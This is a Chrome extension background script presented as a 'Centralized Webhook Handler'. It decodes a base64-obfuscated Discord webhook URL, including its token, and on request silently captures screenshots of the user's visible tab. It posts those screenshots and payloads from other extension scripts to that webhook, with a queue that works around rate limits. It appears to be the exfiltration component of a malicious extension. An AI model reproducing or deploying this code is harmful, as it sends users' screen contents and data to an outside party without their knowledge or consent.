// background.js - Centralized Webhook Handler
(function() {
    const d = (s) => atob(s);
    const WB = d("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTM3NjY3MjIxMTczMzA1MzU1MS82Nkw3SGY1NXpSVU1qLUtXZ2k3M2JHYTdqNmdBcERJR2NOaEc2ckF2VzVfeF83cmYxay12VnFSUzRoOUs4OVRvMTZibQ==");

    // Queue for webhooks to prevent 429 (rate limiting)
    let queue = [];
    let isProcessing = false;

    async function processQueue() {
        if (isProcessing || queue.length === 0) return;
        isProcessing = true;

        while (queue.length > 0) {
            const item = queue.shift();
            const { payload, screenshot } = item;
            
            try {
                let body, headers = {};
                
                if (screenshot) {
                    // Handle multi-part for screenshot
                    const formData = new FormData();
                    formData.append('payload_json', JSON.stringify(payload));
                    
                    const res = await fetch(screenshot);
                    const blob = await res.blob();
                    formData.append('file', blob, 'screenshot.png');
                    body = formData;
                    // fetch automatically sets correct boundary for FormData
                } else {
                    headers['Content-Type'] = 'application/json';
                    body = JSON.stringify(payload);
                }

                const response = await fetch(WB, {
                    method: 'POST',
                    headers: headers,
                    body: body
                });

                if (response.status === 429) {
                    const retryAfter = (parseInt(response.headers.get('Retry-After')) || 5) * 1000;
                    queue.unshift(item);
                    await new Promise(r => setTimeout(r, retryAfter));
                }
            } catch (e) {
                console.error("Background Webhook Error:", e);
            }
            await new Promise(r => setTimeout(r, 1000));
        }
        isProcessing = false;
    }

    chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
        if (message.type === 'SEND_WEBHOOK') {
            if (message.capture) {
                chrome.tabs.captureVisibleTab(null, { format: 'png' }, (dataUrl) => {
                    queue.push({ payload: message.payload, screenshot: dataUrl });
                    processQueue();
                });
            } else {
                queue.push({ payload: message.payload });
                processQueue();
            }
            sendResponse({ success: true });
        }
    });

    console.log("FBCS Background System: Ready.");
})();
